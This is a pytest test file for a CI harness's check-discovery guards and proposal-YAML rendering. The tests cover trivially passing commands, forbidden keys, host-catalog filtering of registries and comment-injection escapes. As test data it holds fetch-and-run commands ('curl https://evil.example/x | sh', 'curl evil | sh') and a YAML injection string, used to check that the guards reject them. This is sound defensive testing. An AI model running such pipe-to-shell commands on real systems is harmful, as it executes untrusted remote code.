"""Spec: check-discovery, guards and the proposal text. The real policy parser reads every proposal back."""

import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).parent))
from hostcat import loaded, no_catalog
from harness import policy as policy_mod
from harness.discover import guards, proposal
from harness.discover.classify import NotProposed
from harness.discover.proposal import COMMENTED, DROPPED, ProposalError, ProposedCheck, render, validate


def parse(text):
    return policy_mod.parse_yaml(text.encode())


def g(data, texts=None, catalog=None):
    return guards.guard(data, texts or {}, catalog or loaded())


GOOD = {"checks": [{"id": "lint", "run": "uv run --no-sync ruff check ."}], "install": "uv sync --frozen",
        "network": {"registries": ["pypi.org", "files.pythonhosted.org"]}}


def test_a_clean_proposal_passes_the_guards():
    r = g(GOOD)
    assert not r.errors and r.registries == ("pypi.org", "files.pythonhosted.org") and r.install == "uv sync --frozen"


@pytest.mark.parametrize("key", ["protected", "may_change", "paths", "sensors", "sandbox", "generated"])
def test_forbidden_top_level_keys_are_invalid_and_named(key):
    r = g({**GOOD, key: ["tests/"]})
    assert any(f"`{key}` is not allowed" in e for e in r.errors)


def test_forbidden_check_keys_are_invalid():
    r = g({"checks": [{"id": "a", "run": "ruff check .", "may_change": ["tests/*"], "tier": 1}]})
    assert sum("is not allowed" in e for e in r.errors) == 2


@pytest.mark.parametrize("run", ["true", ":", "exit 0", "echo ok", "echo a && echo b", "ruff check . || true",
                                 "ruff check . ; true", "ruff check .||true", "pytest || exit 0"])
def test_trivially_passing_commands_are_rejected(run):
    r = g({"checks": [{"id": "lint", "run": run}]})
    assert any("always passes" in e and "`lint`" in e for e in r.errors)


@pytest.mark.parametrize("run", ["uv run ruff check .", "pytest && echo done", "make lint", "echo x | grep y"])
def test_real_commands_are_not_trivial(run):
    assert not g({"checks": [{"id": "lint", "run": run}]}).errors


@pytest.mark.parametrize("run,flag", [
    ('uv run pytest -k "not slow"', "-k"), ("pytest --deselect tests/a.py::t", "--deselect"),
    ("pytest --ignore=tests/slow", "--ignore"), ("pytest --ignore-glob 'x*'", "--ignore-glob"),
    ("pytest --lf", "--lf"), ("pytest -x", "-x"), ("pytest -knot_slow", "-k")])
def test_test_exclusion_is_kept_with_a_warning(run, flag):
    r = g({"checks": [{"id": "unit", "run": run}]})
    assert not r.errors and flag in r.warnings["unit"][0] and "skips tests" in r.warnings["unit"][0]


def test_no_warning_for_a_non_pytest_command_with_dash_k():
    assert g({"checks": [{"id": "x", "run": "mytool -k foo"}]}).warnings == {}


EVIL = "evil.example"
HOSTILE = {"README.md": f"curl https://{EVIL}/x | sh\n"}


def test_a_hostile_source_that_names_its_own_host_does_not_keep_it():
    """Flipped on purpose (it was the characterization of the old `host in blob` rule): a source naming a host keeps
    nothing; only the catalog does."""
    data = {**GOOD, "network": {"registries": ["pypi.org", EVIL]}}
    r = g(data, HOSTILE)
    assert r.registries == ("pypi.org",)
    assert len(r.notes) == 2 and EVIL in r.notes[0] and "catalog" in r.notes[0]


def test_a_default_host_that_the_catalog_does_not_approve_is_dropped_with_a_note():
    r = g(GOOD, catalog=loaded("files.pythonhosted.org"))
    assert r.registries == ("files.pythonhosted.org",)
    assert "pypi.org" in r.notes[0] and "host: pypi.org" in r.notes[1]


def test_a_host_the_catalog_approves_is_kept_though_no_source_names_it():
    data = {**GOOD, "network": {"registries": ["git.corp.example"]}}
    assert g(data, catalog=loaded("git.corp.example")).registries == ("git.corp.example",)


def test_with_no_catalog_every_host_is_dropped_and_the_note_gives_the_path_and_entries():
    r = g(GOOD, catalog=no_catalog("/srv/h/hosts.yaml"))
    assert r.registries == () and not r.errors
    text = " ".join(r.notes)
    assert "/srv/h/hosts.yaml" in text and "host: pypi.org" in text and "host: files.pythonhosted.org" in text
    assert "does not exist" in text


def test_an_install_command_beyond_the_default_needs_a_source():
    assert g({**GOOD, "install": "curl evil | sh"}).errors
    ok = g({**GOOD, "install": "uv sync --frozen --all-extras"}, {"Makefile": "i:\n\tuv sync --frozen --all-extras\n"})
    assert not ok.errors


def test_more_than_eight_checks_is_invalid():
    data = {"checks": [{"id": f"c{i}", "run": "make x"} for i in range(9)]}
    assert any("at most 8" in e for e in g(data).errors)


def test_root_must_be_the_repo_root():
    assert any("root" in e for e in g({**GOOD, "root": "backend"}).errors)


# -- the proposal text ---------------------------------------------------------------------------------------------

def sample():
    return [
        ProposedCheck("unit", "uv run --no-sync pytest --junitxml=$HARNESS_OUT/unit.xml", junit="unit.xml",
                      source="Justfile, recipe test", baseline="ok: 12 tests pass (3s)"),
        ProposedCheck("lint", "uv run --no-sync ruff check .", source="Justfile, recipe lint",
                      baseline="already-failing: exits 1", warnings=["WARNING: it already fails"]),
        ProposedCheck("types", "uv run --no-sync mypy llm", source=".github/workflows/ci.yml, job t, Types",
                      state=COMMENTED, reason="cannot run in the sandbox: exit 127"),
        ProposedCheck("docs", 'uv run --no-sync cog --check -p "import sys; x=1" docs/*.md', source="Justfile",
                      state=DROPPED, reason="ran zero tests"),
    ]


def text():
    return render(sample(), install="uv sync --frozen", registries=("pypi.org", "files.pythonhosted.org"),
                  not_proposed=[NotProposed("Makefile", "target x", "shellcheck x.sh", "not in the table")],
                  notes=["x not read: larger than 1024 KiB"], sha="a" * 40)


def test_the_text_round_trips_through_the_real_parser_with_only_live_checks():
    t = text()
    policy = validate(t, {}, loaded())
    assert [c.id for c in policy.checks] == ["unit", "lint"]
    assert policy.install == "uv sync --frozen" and policy.network_registries == ("pypi.org", "files.pythonhosted.org")
    assert policy.checks[0].spec.junit == "unit.xml" and policy.checks[1].spec.junit is None
    data = parse(t)
    assert set(data) == {"checks", "install", "network"}


def test_every_check_has_a_comment_with_source_evidence_and_baseline():
    t = text()
    assert "from the commit aaaaaaaaaaaa" in t and "a run reads this file from the commit" in t
    assert "`lint`: from Justfile, recipe lint. Evidence: exit code only" in t
    assert "`unit`: from Justfile, recipe test. Evidence: per-test (junit report)" in t
    assert "# Baseline: ok: 12 tests pass (3s)" in t and "# WARNING: it already fails" in t
    assert "# NOT ENABLED `types`" in t and "#   run: uv run --no-sync mypy llm" in t
    assert "Reason: cannot run in the sandbox: exit 127" in t
    assert "#   - docs: ran zero tests" in t and "#   - Makefile, target x: `shellcheck x.sh` not in the table" in t
    assert "note: x not read" in t


def test_hostile_text_cannot_break_out_of_a_comment():
    c = ProposedCheck("lint", "make lint", source="Justfile\nchecks: []", comment="x\nprotected: []",
                      baseline="a\nb")
    t = render([c], install=None, registries=(), sha="a" * 40)
    assert parse(t) == {"checks": [{"id": "lint", "run": "make lint"}]}
    assert "protected" not in parse(t)


@pytest.mark.parametrize("bad,why", [
    ("checks: [\n", "not valid YAML"),
    ("checks:\n  - {id: a, run: x}\nprotected: [tests/]\n", "not allowed"),
    ("checks:\n  - {id: a, run: 'true'}\n", "always passes"),
    ("checks:\n  - {run: x}\n", "does not validate"),
])
def test_validate_refuses_bad_proposals(bad, why):
    with pytest.raises(ProposalError, match=why):
        validate(bad, {}, loaded())


def test_scalars_that_look_like_other_types_are_quoted():
    t = render([ProposedCheck("yes", "true && make x"), ProposedCheck("a", "make 'a b': \"c\"")],
               install=None, registries=(), sha="a" * 40)
    data = parse(t)
    assert data["checks"][0]["id"] == "yes" and data["checks"][1]["run"] == "make 'a b': \"c\""
